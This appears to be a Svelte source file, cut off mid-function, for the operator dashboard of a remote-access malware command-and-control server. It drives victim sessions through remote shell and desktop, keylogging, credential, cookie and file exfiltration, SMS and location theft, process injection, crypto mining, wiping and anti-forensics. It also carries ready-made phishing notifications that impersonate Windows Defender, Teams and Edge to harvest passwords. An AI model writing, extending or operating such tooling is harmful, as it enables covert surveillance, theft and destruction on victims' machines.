<script>
  import { onMount, onDestroy, tick } from 'svelte'
  import { sessions, visibleSessions, liveEvents, lightbox, shellReadyId, desktopReadyId, authToken, onlineOperators, authUser } from '../lib/stores.js'
  import { formatBytes, relativeTime, fmtTs, tagColor, sessionLabel, stripAnsi, parseKeylog, renderKeys, fetchDownload } from '../lib/utils.js'
  import { api, mediaUrl, thumbUrl } from '../lib/api.js'
  import { deltaSync, getAllCachedExfil, pushExfilItem, removeExfilItem } from '../lib/sync.js'
  import OpsPanel from '../lib/OpsPanel.svelte'

  let c2SubTab    = 'FEED'
  let selectedSid = null
  let sidCopied = false
  let sessionFilter = ''
  let triggerFeedback = {}

  let sessionTags = {}
  let sessionLocks = {}
  let selTags = []
  let selNotes = []
  let selLock = null
  let selCaps = new Set()

  const TAB_MODULE = {
    SCREENSHOTS: ['screenshot'],
    KEYLOG:      ['keylogger'],
    CLIPBOARD:   ['clipboard'],
    RECON:       ['recon'],
    AUDIO:       ['audio'],
    SMS:         ['sms'],
    LOCATION:    ['location'],
    FILES:       ['file_exfil'],
    CREDS:       ['credentials'],
    REMOTE:      ['remote_desktop'],
    TOAST:       ['toast'],
    DESTRUCT:    ['selfdestruct', 'wiper'],
    MINER:       ['miner'],
    LINTOOLS:    ['pam', 'fakesudo', 'ssh_harvest', 'antiforensics'],
    SHELL:       ['shell'],
  }

  function tabEnabled(t) {
    if (!selectedSid || selCaps.size === 0) return true
    if (currentPlatform === 'android') {
      const androidAlways = new Set([
        'SCREENSHOTS','KEYLOG','CAMERA','ACCOUNTS','APPS','MSG','A11Y','DEBUG',
        'DORMANT','RECON','LOCATION','SMS','FILES','EXFIL','SHELL'
      ])
      if (androidAlways.has(t)) return true
    }
    const mods = TAB_MODULE[t]
    if (!mods) return true
    return mods.some(m => selCaps.has(m))
  }

  let newTagInput = ''
  let newNoteInput = ''
  let notesExpanded = false

  // Command queue
  let queueExpanded = false
  let queueItems = []
  let queueAddCmd = ''
  let queueAddArg = ''
  let queueLoading = false

  async function loadQueue(sid) {
    if (!sid) { queueItems = []; return }
    try {
      const r = await apiJson(`/api/sessions/${sid}/queue`)
      queueItems = r.queue || []
    } catch { queueItems = [] }
  }

  async function removeQueueItem(idx) {
    const r = await apiJson(`/api/sessions/${selectedSid}/queue/${idx}`, { method: 'DELETE' })
    queueItems = r.queue || []
  }

  async function clearQueue() {
    await apiJson(`/api/sessions/${selectedSid}/queue`, { method: 'DELETE' })
    queueItems = []
  }

  async function addQueueItem() {
    const cmd = queueAddCmd.trim()
    if (!cmd) return
    queueLoading = true
    try {
      const r = await apiJson(`/api/sessions/${selectedSid}/queue`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ cmd, arg: queueAddArg.trim() })
      })
      queueItems = r.queue || []
      queueAddCmd = ''
      queueAddArg = ''
    } finally { queueLoading = false }
  }

  let wsShell = null
  let shellOutputs = {}
  $: shellOutput = shellOutputs[selectedSid] || ''
  let shellInput  = ''
  let shellOutputEl = null
  let pendingShellResolve = null
  let shellHistory = []
  let shellHistIdx = -1

  // session list grouping + filter presets
  let sessionGroupBy = 'none'
  let filterPresets = []
  try { filterPresets = JSON.parse(localStorage.getItem('grvkt_sess_presets') || '[]') } catch {}
  let filterPresetName = ''
  let showPresets = false

  // global search
  let globalSearchOpen = false
  let globalSearchQ = ''
  let globalSearchResults = { sessions: [], loot: [], exfil: [] }
  let globalSearching = false

  let screenshotFiles = []
  let keylogFiles     = []
  let clipboardFiles  = []
  let reconFiles      = []
  let audioFiles      = []
  let smsFiles        = []
  let locationFiles   = []
  let debugFiles      = []
  let fileExfilFiles  = []
  let credFiles       = []
  let cookieFiles     = []
  let allFiles        = []
  let exfilSessions   = []
  let exfilArchives   = []
  let archivesLoaded  = false
  let archivingNow    = false

  let _cachedAll      = []
  let _lastEventsLen  = 0

  function _uid() { return String($authUser?.id ?? 'anon') }

  let audioMode = 'single'
  let audioDuration = 10

  let screenshotMode = 'single'
  let screenshotInterval = 30

  let webcamMode = 'single'
  let webcamInterval = 10

  /* ── Android-specific state ── */
  let androidStreamFps = 5
  let androidStreamQuality = 60
  let androidAmbientDur = 10
  let androidOpenUrl = ''
  let androidLaunchPkg = ''
  let androidInstallUrl = ''
  let androidUninstallPkg = ''
  let androidDormantUntil = ''
  let androidMsgTarget = ''
  let androidSimSubId = ''
  let androidSimTo = ''
  let androidSimMsg = ''
  let androidA11yTapX = ''
  let androidA11yTapY = ''
  let androidA11ySwX1 = ''
  let androidA11ySwY1 = ''
  let androidA11ySwX2 = ''
  let androidA11ySwY2 = ''
  let androidA11ySwDur = '300'
  let androidA11yTextId = ''
  let androidA11yText = ''
  let androidA11yNodeId = ''
  let androidA11yScrollDir = 'down'
  let androidPermName = ''
  let androidOverlayContent = ''
  let androidOverlayX = '100'
  let androidOverlayY = '100'
  let androidOverlayW = '300'
  let androidOverlayH = '80'
  let androidOverlayId = ''
  let androidNotifSuppressPkg = ''
  let androidNotifSuppressRegex = ''
  let androidNotifDismissPkg = ''
  let androidSettingsAction = ''
  let androidModUrl = ''
  let androidModClass = ''
  let androidModName = ''
  let androidModNamedUrl = ''
  let androidModNamedClass = ''
  let androidModExecName = ''
  let androidModUnloadName = ''
  let androidModInvokeName = ''
  let androidModInvokeMethod = ''
  let androidModInvokeArg = ''
  let androidModKey = ''
  let androidMediaPhotoId = ''
  let androidMediaVideoId = ''
  let androidMediaDocId = ''
  let androidMediaLimit = '20'
  let androidAppCheckPkgs = ''
  let androidCamSide = 'back'

  let filesTagFilter = 'ALL'
  let expandedFiles  = {}
  let selectedPayload = ''


  /* ── PROCESSES tab ── */
  let procList = []
  let procTableWrap
  let procLoading = false
  let procFilter = ''
  let procLastTs = null
  let _procHandled = new Set()
  let procSortCol = 'name'
  let procSortDir = 1
  let procUserFilter = 'all'
  let procAutoRefresh = false
  let _procTimer = null
  let expandedPid = null
  let procInjectPid = null
  let procInjectTech = ''
  let sessionModules = {}
  let procActionLog = []

  /* ── FILESBROWSER tab ── */
  let fsPath = ''
  let fsPathInput = ''
  let fsEntries = []
  let fsLoading = false
  let fsHistory = []
  let fsReadResults = []
  let _fsHandled = new Set()
  let fsPushFile = null
  let fsPushDest = ''
  let fsPushing = false
  let fsPushResults = []

  $: {
    const ev = $liveEvents[0]
    if (ev && ev.session === selectedSid && ev.rel_path && !_procHandled.has(ev.rel_path) && !_fsHandled.has(ev.rel_path)) {
      if (ev.tag === 'PROCLIST') {
        _procHandled.add(ev.rel_path)
        procLoading = false
        procLastTs = ev.ts
        api(`/api/exfil/file/${ev.rel_path}`).then(r => r.text()).then(async t => {
          const _st = procTableWrap?.scrollTop ?? 0
          try { procList = JSON.parse(t) } catch { procList = [] }
          await tick()
          if (procTableWrap) procTableWrap.scrollTop = _st
        }).catch(() => { procList = [] })
      } else if (ev.tag === 'PROCINJECT' || ev.tag === 'PROCACT') {
        _procHandled.add(ev.rel_path)
        api(`/api/exfil/file/${ev.rel_path}`).then(r => r.text()).then(t => {
          procActionLog = [{ tag: ev.tag, ts: ev.ts, data: t }, ...procActionLog].slice(0, 20)
        }).catch(() => {})
      } else if (ev.tag === 'FSLIST') {
        _fsHandled.add(ev.rel_path)
        fsLoading = false
        api(`/api/exfil/file/${ev.rel_path}`).then(r => r.text()).then(t => {
          try { const d = JSON.parse(t); fsPath = d.path || fsPath; fsEntries = d.entries || [] } catch { fsEntries = [] }
        }).catch(() => { fsEntries = [] })
      } else if (ev.tag === 'FSREAD') {
        _fsHandled.add(ev.rel_path)
        fsReadResults = [{ rel_path: ev.rel_path, filename: ev.filename, size: ev.size, ts: ev.ts }, ...fsReadResults].slice(0, 20)
      }
    }
  }

  function refreshProcList() {
    procLoading = true
    procList = []
    triggerCmd('proclist')
  }

  function killProc(pid) {
    triggerCmd('proc', `kill:${pid}`)
  }

  function suspendProc(pid) { triggerCmd('proc', `suspend:${pid}`) }
  function resumeProc(pid)  { triggerCmd('proc', `resume:${pid}`) }
  function setPriority(pid, level) { triggerCmd('proc', `priority:${pid}:${level}`) }
  function injectProc(pid, tech) {
    if (!pid || !tech) return
    triggerCmd('proc', `inject:${pid}:${tech}`)
    procInjectPid = null
    procInjectTech = ''
  }

  function sortProc(col) {
    if (procSortCol === col) procSortDir = -procSortDir
    else { procSortCol = col; procSortDir = 1 }
  }

  function toggleProcAutoRefresh() {
    procAutoRefresh = !procAutoRefresh
    if (_procTimer) { clearInterval(_procTimer); _procTimer = null }
    if (procAutoRefresh) _procTimer = setInterval(() => { if (selectedSid) refreshProcList() }, 10000)
  }

  function browseFs(path) {
    if (!path) return
    fsLoading = true
    fsEntries = []
    if (fsPath && fsPath !== path) fsHistory = [...fsHistory, fsPath]
    triggerCmd('fs', `list:${path}`)
  }

  function fsBrowseUp() {
    if (fsHistory.length === 0) return
    const prev = fsHistory[fsHistory.length - 1]
    fsHistory = fsHistory.slice(0, -1)
    fsLoading = true
    fsEntries = []
    triggerCmd('fs', `list:${prev}`)
  }

  function fsGetFile(path) {
    triggerCmd('fs', `read:${path}`)
  }

  function fsDeleteEntry(path) {
    triggerCmd('fs', `del:${path}`)
  }

  async function pushFile() {
    if (!fsPushFile || !fsPushDest.trim() || !selectedSid) return
    fsPushing = true
    const name = fsPushFile.name
    const dest = fsPushDest.trim()
    try {
      const fd = new FormData()
      fd.append('file', fsPushFile)
      fd.append('dest_path', dest)
      const res = await api(`/api/sessions/${selectedSid}/upload`, {method: 'POST', body: fd})
      if (!res.ok) throw new Error(await res.text())
      fsPushResults = [{filename: name, dest, ok: true, ts: Date.now()/1000}, ...fsPushResults].slice(0, 10)
      fsPushFile = null
      fsPushDest = ''
    } catch {
      fsPushResults = [{filename: name, dest, ok: false, ts: Date.now()/1000}, ...fsPushResults].slice(0, 10)
    } finally {
      fsPushing = false
    }
  }

  async function deleteExfilFile(relPath) {
    if (!confirm(`Delete from C2 server?\n${relPath}`)) return
    await api(`/api/exfil/file/${relPath}`, {method: 'DELETE'})
    fsReadResults = fsReadResults.filter(f => f.rel_path !== relPath)
  }

  const _dlInFlight = new Set()
  async function downloadExfilFile(relPath, filename) {
    if (_dlInFlight.has(relPath)) return
    _dlInFlight.add(relPath)
    try {
      const r = await api('/api/exfil/dl-ticket', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({rel_path: relPath})})
      if (!r.ok) { alert('Download failed — could not create download link'); return }
      const {ticket} = await r.json()
      const a = document.createElement('a')
      a.href = `/api/exfil/dl/${ticket}`
      a.download = filename || ''
      document.body.appendChild(a); a.click(); document.body.removeChild(a)
    } finally {
      _dlInFlight.delete(relPath)
    }
  }

  async function deleteAllSessionExfil() {
    if (!confirm(`Delete ALL exfil data for this session?\nThis cannot be undone.`)) return
    await api(`/api/sessions/${selectedSid}/exfil`, {method: 'DELETE'})
    fsReadResults = []
  }

  async function deleteSessionRecord() {
    if (!confirm(`Permanently delete session and all data?\nThis cannot be undone.`)) return
    await api(`/api/sessions/${selectedSid}`, {method: 'DELETE'})
  }

  async function dismissSession(sid) {
    await api(`/api/sessions/${sid}`, {method: 'DELETE'})
    sessions.update(arr => arr.filter(s => s.id !== sid))
    if (selectedSid === sid) selectedSid = null
  }

  async function clearInactiveSessions() {
    const count = $sessions.filter(s => s.active === false).length
    if (!confirm(`Delete all ${count} inactive sessions and their data?`)) return
    await api('/api/sessions?inactive=1', {method: 'DELETE'})
    sessions.update(arr => arr.filter(s => s.active !== false))
  }

  /* ── MINER tab ── */
  let minerStat = null

  let _minerPolling = false
  let _lastMinerRelPath = ''

  async function _fetchMinerStat(afterTs) {
    _minerPolling = true
    for (let i = 0; i < 12; i++) {
      await new Promise(r => setTimeout(r, 1500))
      try {
        const r = await api(`/api/exfil/list?after=${afterTs}`)
        if (!r.ok) { console.warn('[miner poll] list status', r.status); continue }
        const files = await r.json()
        const matches = files.filter(f => f.tag === 'MINERSTAT' && f.session === selectedSid)
        console.log('[miner poll] i='+i+' sid='+selectedSid+' after='+afterTs+' total='+files.length+' matches='+matches.length, matches.map(f=>f.rel_path))
        const ev = matches.find(f => f.rel_path !== _lastMinerRelPath)
        if (ev?.rel_path) {
          _lastMinerRelPath = ev.rel_path
          const f = await api(`/api/exfil/file/${ev.rel_path}`)
          if (f.ok) { const t = await f.text(); try { minerStat = JSON.parse(t) } catch {} }
          _minerPolling = false
          return
        }
      } catch(e) { console.warn('[miner poll] error', e) }
    }
    _minerPolling = false
  }

  function minerStart(mode) {
    const ts = Math.floor(Date.now() / 1000) - 2
    triggerCmd('miner', mode || '')
    _fetchMinerStat(ts)
  }
  function minerStop() {
    const ts = Math.floor(Date.now() / 1000) - 2
    triggerCmd('miner', 'stop')
    _fetchMinerStat(ts)
  }
  function minerStatus() {
    const ts = Math.floor(Date.now() / 1000) - 2
    triggerCmd('miner', 'status')
    _fetchMinerStat(ts)
  }

  const TOAST_AUMIDS = [
    { label: 'Edge',             value: 'MSEdge' },
    { label: 'Teams',            value: 'MSTeams_8wekyb3d8bbwe!MSTeams' },
    { label: 'Windows Security', value: 'Microsoft.Windows.SecHealthUI_cw5n1h2txyewy!SecHealthUI' },
    { label: 'Outlook / Mail',   value: 'microsoft.windowscommunicationsapps_8wekyb3d8bbwe!microsoft.windowslive.mail' },
    { label: 'Custom',           value: '__custom__' },
  ]
  const TOAST_SCENARIOS = [
    { label: 'Blank',
      aumid: 'MSEdge', title: '', body: '', btn: '', url: '' },
    { label: 'Edge: Re-authenticate',
      aumid: 'MSEdge',
      title: 'Action Required',
      body: 'Your session requires re-authentication. Click to continue.',
      btn: 'Continue', url: '' },
    { label: 'Edge: Windows Update',
      aumid: 'MSEdge',
      title: 'Windows Update',
      body: 'A critical security update is ready to install. Restart required.',
      btn: 'Install Now', url: '' },
    { label: 'Teams: Incoming Call',
      aumid: 'MSTeams_8wekyb3d8bbwe!MSTeams',
      title: 'Incoming Call',
      body: 'Hey, can you jump on a quick call? It\'s urgent.',
      btn: 'Join Call', url: '' },
    { label: 'Defender: Threat Detected',
      aumid: 'Microsoft.Windows.SecHealthUI_cw5n1h2txyewy!SecHealthUI',
      title: 'Threat Detected',
      body: 'Windows Defender has blocked suspicious activity. Review now.',
      btn: 'Review', url: '' },
    { label: 'Defender: Password Expiry',
      aumid: 'Microsoft.Windows.SecHealthUI_cw5n1h2txyewy!SecHealthUI',
      title: 'Password Expires Soon',
      body: 'Your domain password expires in 1 day. Change it to avoid being locked out.',
      btn: 'Change Password', url: '' },
  ]
  let toastAumidKey  = 'MSEdge'
  let toastCustomAumid = ''
  let toastTitle     = ''
  let toastBody      = ''
  let toastBtnText   = ''
  let toastBtnUrl    = ''
  let toastSending   = false
  let toastStatus    = null

  function applyToastScenario(sc) {
    toastAumidKey = sc.aumid
    toastTitle    = sc.title
    toastBody     = sc.body
    toastBtnText  = sc.btn
    toastBtnUrl   = sc.url
  }

  async function sendToast() {
    if (!selectedSid) return
    const aumid = toastAumidKey === '__custom__' ? toastCustomAumid.trim() : toastAumidKey
    if (!aumid || !toastTitle.trim()) return
    const arg = [aumid, toastTitle, toastBody, toastBtnText, toastBtnUrl].join('||')
    toastSending = true; toastStatus = null
    try {
      const r = await api(`/api/sessions/${selectedSid}/command`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ cmd: 'toast', arg })
      })
      if (r.ok) toastStatus = { ok: true, msg: 'Toast dispatched.' }
      else toastStatus = { ok: false, msg: 'Command failed.' }
    } catch (e) {
      toastStatus = { ok: false, msg: e.message }
    } finally { toastSending = false }
  }
  let fileContents   = {}
  let exfilExpanded  = {}
  let exfilContents  = {}
  let exfilPathInput = ''

  let keylogMerged  = ''
  let keylogLoading = false

  let payloadFiles     = []
  let payloadUploading = false
  let payloadUploadMsg = ''

  let loadFile         = null
  let loadArgs         = ''
  let loadType         = 'bof'
  let loadRunning      = false
  let loadStatus       = ''
  $: if (currentPlatform === 'linux' && (loadType === 'pe' || loadType === 'dotnet')) loadType = 'bof'

  // LINTOOLS state
  let linFakeSudoPolkitText = ''
  let linAfUser = ''
  let linAfTimestompTarget = ''
  let linAfTimestompRef = ''


  let autoRefreshScreenshots = false
  let autoRefreshTimer = null

  let rdActive = false
  let rdWs = null
  let rdCanvas = null
  let rdCtx = null
  let rdHasFrame = false
  let rdScreenW = 0
  let rdScreenH = 0
  let rdReconnectTimer = null
  let rdFps = 0
  let rdFrameCount = 0
  let rdFpsTimer = null
  let rdViewerEl = null
  let isDragging = false
  let rdDragBtn = 0
  let rdLastMove = 0

  function rdStart() {
    if (!selectedSid) return
    rdActive = true
    rdHasFrame = false
    triggerCmd('remote_desktop', 'start')
    rdFps = 0; rdFrameCount = 0
    rdFpsTimer = setInterval(() => { rdFps = rdFrameCount; rdFrameCount = 0 }, 1000)
    rdConnectWs()
  }
  function rdStop() {
    rdActive = false
    triggerCmd('remote_desktop', 'stop')
    rdDisconnectWs()
    if (rdReconnectTimer) { clearTimeout(rdReconnectTimer); rdReconnectTimer = null }
    if (rdFpsTimer) { clearInterval(rdFpsTimer); rdFpsTimer = null }
    rdFps = 0
    rdHasFrame = false
  }
  function rdConnectWs() {
    if (!selectedSid || !rdActive) return
    const proto = location.protocol === 'https:' ? 'wss' : 'ws'
    const token = $authToken
    const qs = token ? `?token=${encodeURIComponent(token)}` : ''
    rdWs = new WebSocket(`${proto}://${location.host}/ws/desktop/${selectedSid}${qs}`)
    rdWs.binaryType = 'arraybuffer'
    rdWs.onopen = () => {}
    rdWs.onmessage = (e) => {
      if (!(e.data instanceof ArrayBuffer) || e.data.byteLength < 8) return
      const view = new DataView(e.data)
      const sw = view.getUint16(0)
      const sh = view.getUint16(2)
      const tileSize = view.getUint8(4)
      const mode = view.getUint8(5)
      const numTiles = view.getUint16(6)
      rdScreenW = sw; rdScreenH = sh

      if (!rdCanvas) return
      if (rdCanvas.width !== sw || rdCanvas.height !== sh) {
        rdCanvas.width = sw; rdCanvas.height = sh
        rdCtx = rdCanvas.getContext('2d')
      }
      if (!rdCtx) rdCtx = rdCanvas.getContext('2d')

      if (mode === 1) {
        const jpegData = new Uint8Array(e.data, 8)
        const blob = new Blob([jpegData], { type: 'image/jpeg' })
        createImageBitmap(blob).then(bmp => {
          rdCtx.drawImage(bmp, 0, 0); bmp.close()
          rdHasFrame = true
        }).catch(() => {})
      } else {
        let off = 8
        for (let i = 0; i < numTiles; i++) {
          if (off + 6 > e.data.byteLength) break
          const col = view.getUint8(off)
          const row = view.getUint8(off + 1)
          const jpegLen = view.getUint32(off + 2)
          if (off + 6 + jpegLen > e.data.byteLength) break
          const jpegData = new Uint8Array(e.data, off + 6, jpegLen)
          off += 6 + jpegLen
          const tx = col * tileSize, ty = row * tileSize
          const blob = new Blob([jpegData], { type: 'image/jpeg' })
          createImageBitmap(blob).then(bmp => {
            rdCtx.drawImage(bmp, tx, ty); bmp.close()
          }).catch(() => {})
        }
        rdHasFrame = true
      }
      rdFrameCount++
    }
    rdWs.onclose = () => {
      rdWs = null
      if (rdActive) setTimeout(() => rdConnectWs(), 2000)
    }
    rdWs.onerror = () => {}
  }
  function rdDisconnectWs() {
    if (rdWs) { rdWs.close(); rdWs = null }
    rdHasFrame = false; rdCtx = null
  }
  function rdSendInput(cmd) {
    if (rdWs && rdWs.readyState === WebSocket.OPEN) {
      rdWs.send(cmd)
    } else {
      const parts = cmd.split(' ')
      const t = parts[0]
      const btnLabel = (n) => n === '2' ? 'right' : 'left'
      if (t === 'C' && parts.length === 4) {
        triggerCmd('remote_desktop', `click:${parts[1]}:${parts[2]}:${btnLabel(parts[3])}`)
      } else if (t === 'P' && parts.length === 4) {
        triggerCmd('remote_desktop', `press:${parts[1]}:${parts[2]}:${btnLabel(parts[3])}`)
      } else if (t === 'U' && parts.length === 4) {
        triggerCmd('remote_desktop', `mouseup:${parts[1]}:${parts[2]}:${btnLabel(parts[3])}`)
      } else if (t === 'D') {
        triggerCmd('remote_desktop', `dblclick:${parts[1]}:${parts[2]}`)
      } else if (t === 'M') {
        triggerCmd('remote_desktop', `move:${parts[1]}:${parts[2]}`)
      } else if (t === 'K') {
        triggerCmd('remote_desktop', `key:${parts[1]}:${parts[2]}`)
      } else if (t === 'T') {
        triggerCmd('remote_desktop', `type:${parts.slice(1).join(' ')}`)
      } else if (t === 'S') {
        triggerCmd('remote_desktop', `scroll:${parts[1]}:${parts[2]}:${parts[3]}`)
      } else if (t === 'R') {
        triggerCmd('remote_desktop', 'refresh')
      }
    }
  }
  function rdCoords(e) {
    const el = rdCanvas || (rdViewerEl && rdViewerEl.querySelector('canvas')) || e.currentTarget
    const r = el.getBoundingClientRect()
    return [
      ((e.clientX - r.left) / r.width).toFixed(4),
      ((e.clientY - r.top) / r.height).toFixed(4)
    ]
  }
  function rdMouseDown(e) {
    if (!selectedSid || !rdActive) return
    e.preventDefault()
    e.currentTarget.focus()
    isDragging = true
    rdDragBtn = e.button
    const [fx, fy] = rdCoords(e)
    rdSendInput(`P ${fx} ${fy} ${rdDragBtn}`)
  }
  function rdMouseMove(e) {
    if (!isDragging || !rdActive) return
    const now = Date.now()
    if (now - rdLastMove < 33) return
    rdLastMove = now
    const [fx, fy] = rdCoords(e)
    rdSendInput(`M ${fx} ${fy}`)
  }
  function rdMouseUp(e) {
    if (!rdActive || !isDragging) return
    isDragging = false
    const [fx, fy] = rdCoords(e)
    rdSendInput(`U ${fx} ${fy} ${e.button}`)
  }
  function rdRefresh() {
    rdSendInput('R')
  }
  const CODE_TO_VK = {
    Backspace:8, Tab:9, Enter:13, NumpadEnter:13,
    ShiftLeft:16, ShiftRight:16, ControlLeft:17, ControlRight:17,
    AltLeft:18, AltRight:18, Pause:19, CapsLock:20, Escape:27,
    Space:32, PageUp:33, PageDown:34, End:35, Home:36,
    ArrowLeft:37, ArrowUp:38, ArrowRight:39, ArrowDown:40,
    Insert:45, Delete:46, MetaLeft:91, MetaRight:92,
    F1:112,F2:113,F3:114,F4:115,F5:116,F6:117,
    F7:118,F8:119,F9:120,F10:121,F11:122,F12:123,
    Semicolon:186, Equal:187, Comma:188, Minus:189,
    Period:190, Slash:191, Backquote:192,
    BracketLeft:219, Backslash:220, BracketRight:221, Quote:222,
    NumpadMultiply:106, NumpadAdd:107, NumpadSubtract:109,
    NumpadDecimal:110, NumpadDivide:111,
  }
  function codeToVk(e) {
    if (CODE_TO_VK[e.code] !== undefined) return CODE_TO_VK[e.code]
    const m = e.code.match(/^Key([A-Z])$/)
    if (m) return m[1].charCodeAt(0)
    const d = e.code.match(/^Digit(\d)$/)
    if (d) return d[1].charCodeAt(0)
    const np = e.code.match(/^Numpad(\d)$/)
    if (np) return 96 + parseInt(np[1])
    return e.keyCode || 0
  }
  function rdScroll(e) {
    if (!selectedSid || !rdActive) return
    const [fx, fy] = rdCoords(e)
    const delta = e.deltaY > 0 ? -3 : 3
    rdSendInput(`S ${fx} ${fy} ${delta}`)
  }
  function rdKeyDown(e) {
    if (!selectedSid || !rdActive) return
    e.preventDefault()
    if (e.key.length === 1 && !e.ctrlKey && !e.altKey && !e.metaKey) {
      rdSendInput(`T ${e.key}`)
    } else {
      const vk = codeToVk(e)
      if (vk) rdSendInput(`K ${vk} 1`)
    }
  }
  function rdKeyUp(e) {
    if (!selectedSid || !rdActive) return
    e.preventDefault()
    const vk = codeToVk(e)
    if (vk && (e.key.length > 1 || e.ctrlKey || e.altKey || e.metaKey)) {
      rdSendInput(`K ${vk} 0`)
    }
  }

  $: if ($desktopReadyId !== null && $desktopReadyId === selectedSid && rdActive && !rdWs) {
    rdConnectWs()
  }

  $: filteredAllFiles = filesTagFilter === 'ALL'
    ? allFiles
    : allFiles.filter(f => f.tag === filesTagFilter)

  $: if ($shellReadyId !== null && $shellReadyId === selectedSid && pendingShellResolve) {
    const resolve = pendingShellResolve
    pendingShellResolve = null
    resolve(true)
  }

  let mounted = false
  $: if (mounted && $liveEvents.length > _lastEventsLen) {
    const addedCount = $liveEvents.length - _lastEventsLen
    const newEvs = $liveEvents.slice(0, addedCount)
    _lastEventsLen = $liveEvents.length
    for (const ev of newEvs) {
      if (ev?.type === 'exfil') {
        const entry = { filename: ev.filename, rel_path: ev.rel_path, session: ev.session, tag: ev.tag, size: ev.size || 0, ts: ev.ts, orig_path: ev.orig_path || '' }
        pushExfilItem(_uid(), entry)
        _cachedAll = [entry, ..._cachedAll.filter(f => f.rel_path !== entry.rel_path)]
        _apply()
      }
    }
  }

  async function loadAllSessionMeta() {
    for (const s of $sessions) {
      try {
        const [tags, lock] = await Promise.all([
          api(`/api/sessions/${s.id}/tags`).then(r => r.ok ? r.json() : []),
          api(`/api/sessions/${s.id}/lock`).then(r => r.ok ? r.json() : null),
        ])
        if (tags.length) sessionTags = { ...sessionTags, [s.id]: tags }
        if (lock && lock.locked_at) sessionLocks = { ...sessionLocks, [s.id]: lock }
      } catch {}
    }
  }

  let prevSessionCount = 0
  $: if ($sessions.length !== prevSessionCount) {
    prevSessionCount = $sessions.length
    if (mounted) loadAllSessionMeta()
  }

  onMount(async () => {
    mounted = true
    _cachedAll = await getAllCachedExfil(_uid())
    _apply()
    await refreshExfilLists()
    loadAllSessionMeta()
  })
  onDestroy(() => {
    disconnectShellWs()
    if (autoRefreshTimer) clearInterval(autoRefreshTimer)
    rdDisconnectWs()
    if (rdReconnectTimer) clearTimeout(rdReconnectTimer)
    if (rdFpsTimer) clearInterval(rdFpsTimer)
    window.removeEventListener('mousemove', onSessResizeMove)
    window.removeEventListener('mouseup', stopSessResize)
  })

  // ── Session sidebar resize ──────────────────────────────────────────
  let sessWidth = parseInt(localStorage.getItem('grvkt_c2_sw') || '260')
  let sessResizing = false, sessStartX = 0, sessStartW = 0
  function startSessResize(e) {
    sessResizing = true; sessStartX = e.clientX; sessStartW = sessWidth
    document.body.style.cursor = 'col-resize'
    document.body.style.userSelect = 'none'
    window.addEventListener('mousemove', onSessResizeMove)
    window.addEventListener('mouseup', stopSessResize)
  }
  function onSessResizeMove(e) {
    if (!sessResizing) return
    sessWidth = Math.max(180, Math.min(460, sessStartW + (e.clientX - sessStartX)))
  }
  function stopSessResize() {
    sessResizing = false
    document.body.style.cursor = ''; document.body.style.userSelect = ''
    localStorage.setItem('grvkt_c2_sw', sessWidth)
    window.removeEventListener('mousemove', onSessResizeMove)
    window.removeEventListener('mouseup', stopSessResize)
  }

  function appendShell(text) {
    shellOutputs[selectedSid] = (shellOutputs[selectedSid] || '') + text
    shellOutputs = { ...shellOutputs }
  }

  function setShell(text) {
    shellOutputs = { ...shellOutputs, [selectedSid]: text }
  }

  function connectShellWs(sid) {
    disconnectShellWs()
    setShell('')
    const proto = location.protocol === 'https:' ? 'wss' : 'ws'
    const qs = $authToken ? `?token=${encodeURIComponent($authToken)}` : ''
    wsShell = new WebSocket(`${proto}://${location.host}/ws/shell/${sid}${qs}`)
    wsShell.onmessage = (e) => {
      if (typeof e.data === 'string') {
        try {
          const msg = JSON.parse(e.data)
          if (msg.type === 'shell_closed' || msg.type === 'error') {
            appendShell(`\n[${msg.type}${msg.msg ? ': '+msg.msg : ''}]\n`)
            scrollShell(); return
          }
        } catch {}
        appendShell(stripAnsi(e.data))
      } else {
        e.data.text().then(t => { appendShell(stripAnsi(t)); scrollShell() }); return
      }
      scrollShell()
    }
    wsShell.onclose = () => { wsShell = null; appendShell('\n[disconnected]\n'); scrollShell() }
    wsShell.onerror = () => wsShell?.close()
  }

  function disconnectShellWs() {
    if (wsShell) { wsShell.onclose = null; wsShell.close(); wsShell = null }
  }

  async function disconnectShell() {
    if (selectedSid) {
      try {
        await api(`/api/sessions/${selectedSid}/shell/stop`, { method: 'POST' })
      } catch {}
    }
    disconnectShellWs()
    appendShell('\n[disconnected by user]\n')
    scrollShell()
  }

  function sendShellInput() {
    if (!wsShell || wsShell.readyState !== WebSocket.OPEN) return
    if (shellInput.trim()) shellHistory = [...shellHistory.slice(-99), shellInput]
    shellHistIdx = -1
    wsShell.send(shellInput + '\n')
    shellInput = ''
  }

  function shellKeydown(e) {
    if (e.key === 'Enter') { e.preventDefault(); sendShellInput() }
    else if (e.key === 'ArrowUp') {
      e.preventDefault()
      if (shellHistory.length) {
        shellHistIdx = Math.min(shellHistIdx + 1, shellHistory.length - 1)
        shellInput = shellHistory[shellHistory.length - 1 - shellHistIdx] || ''
      }
    }
    else if (e.key === 'ArrowDown') {
      e.preventDefault()
      shellHistIdx = Math.max(shellHistIdx - 1, -1)
      shellInput = shellHistIdx >= 0 ? shellHistory[shellHistory.length - 1 - shellHistIdx] : ''
    }
    else if (e.key === 'c' && e.ctrlKey) { e.preventDefault(); wsShell?.send('\x03') }
    else if (e.key === 'd' && e.ctrlKey) { e.preventDefault(); wsShell?.send('\x04') }
  }

  function scrollShell() {
    setTimeout(() => { if (shellOutputEl) shellOutputEl.scrollTop = shellOutputEl.scrollHeight }, 0)
  }

  function selectSession(sid) {
    selectedSid = sid
    sessionFilter = sid
    c2SubTab = 'OVERVIEW'
    notesExpanded = false
    _apply()
    loadSessionMeta(sid)
  }

  async function requestShell() {
    if (!selectedSid) return
    setShell('Requesting shell…\n')
    c2SubTab = 'SHELL'
    const shellReadyPromise = new Promise(resolve => {
      pendingShellResolve = resolve
      setTimeout(() => { pendingShellResolve = null; resolve(false) }, 10000)
    })
    await triggerCmd('shell')
    const ok = await shellReadyPromise
    if (ok) { appendShell('Shell connected.\n'); connectShellWs(selectedSid) }
    else     { appendShell('[error] Shell did not connect within 10 seconds.\n') }
  }

  async function triggerCmd(cmd, arg) {
    if (!selectedSid) return
    if (lockedByOther) return
    try {
      const body = arg ? { cmd, arg } : { cmd }
      const r = await api(`/api/sessions/${selectedSid}/command`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body)
      })
      if (r.ok) {
